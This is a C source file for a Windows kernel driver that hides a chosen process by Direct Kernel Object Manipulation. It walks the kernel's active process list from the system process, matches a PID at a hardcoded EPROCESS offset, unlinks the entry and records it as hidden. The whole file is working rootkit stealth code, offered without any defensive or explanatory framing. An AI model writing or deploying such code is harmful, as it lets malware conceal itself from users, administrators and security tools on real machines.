#include "DKOM.h"



NTSTATUS DKTest() {
	return STATUS_SUCCESS;
}

NTSTATUS DKHidingProcess(ULONG64 pId, BOOL isStrict) {
   
    DbgPrintEx(0, 0, "[+] PID TO LOOK FOR : %llu\n", pId);
    if (pId == SYSTEM_IDLE_PROCESS_ID || pId == SYSTEM_PROCESS_ID) {
        // PID 0 = Idle Process, PID 4 = System Process// 
      //(VOID)DbgPrint(("DKHidingProcess: Refusing to hide critical system process with PID : %llu\n", pId));
        return STATUS_INVALID_PARAMETER;
    }


    LIST_ENTRY* currentList = NULL;
    LIST_ENTRY* previousList = NULL;
    LIST_ENTRY* nextList = NULL;
    NTSTATUS status = STATUS_NOT_FOUND;

   /* PACTEPROCESS currentProcess = (PACTEPROCESS)PsInitialSystemProcess;
    if (!MmIsAddressValid(currentProcess)) {
        DbgPrint("Invalid PsInitialSystemProcess\n");
        return STATUS_UNSUCCESSFUL;
    }*/

    LIST_ENTRY* lastProcessFLink = (LIST_ENTRY*)&((PSHORTENEDACTEPROCESS)PsInitialSystemProcess)->ActiveProcessLinks;
    if (!MmIsAddressValid(lastProcessFLink)) {
        (VOID)DbgPrint("Invalid lastProcessFLink\n");
        return STATUS_UNSUCCESSFUL;
    }

    previousList = lastProcessFLink;
    currentList = previousList->Flink;
    (VOID)DbgPrint("PsInitialSystemProcess: %p\n", PsInitialSystemProcess);
    (VOID)DbgPrint("lastProcessFLink: %p\n", lastProcessFLink);
    (VOID)DbgPrint("previousList: %p\n", previousList);
    (VOID)DbgPrint("currentList (prev->Flink): %p\n", currentList);

    
    while (currentList && currentList != lastProcessFLink) {
        if (!MmIsAddressValid(currentList)) {
            (VOID)DbgPrint("Invalid currentList pointer\n");
            return STATUS_UNSUCCESSFUL;
        }

        PSHORTENEDACTEPROCESS currentProcess = (PSHORTENEDACTEPROCESS)((ULONG64)currentList - 0x2e8);
        
        if (!MmIsAddressValid(currentProcess)) {
            (VOID)DbgPrint("Invalid currentProcess from list\n");
            return STATUS_UNSUCCESSFUL;
        }
        
        (VOID)DbgPrintEx(0, 0, "CURRENT PROCESS ID :%llu\n", (ULONG64)currentProcess->UniqueProcessId);

        if ((ULONG64)currentProcess->UniqueProcessId == pId) {
            nextList = currentList->Flink;

            if (!MmIsAddressValid(nextList)) {
                (VOID)DbgPrint("Invalid nextList when trying to hide process\n");
                return STATUS_UNSUCCESSFUL;
            }

            previousList->Flink = nextList;
            nextList->Blink = previousList;

            currentList->Flink = currentList;
            currentList->Blink = currentList;

            (VOID)DbgPrintEx(0, 0, "[+] Hid process with PID: %llu\n", pId);

            status = Process_AddHiddenProcesses((PEPROCESS)currentProcess);
            return status;
        }

        previousList = currentList;
        nextList = currentList->Flink;
        currentList = nextList;
    }

    (VOID)DbgPrintEx(0, 0, "[-] Did not find process to hide: %llu\n", pId);
    return isStrict ? STATUS_NOT_FOUND : STATUS_SUCCESS;
}

























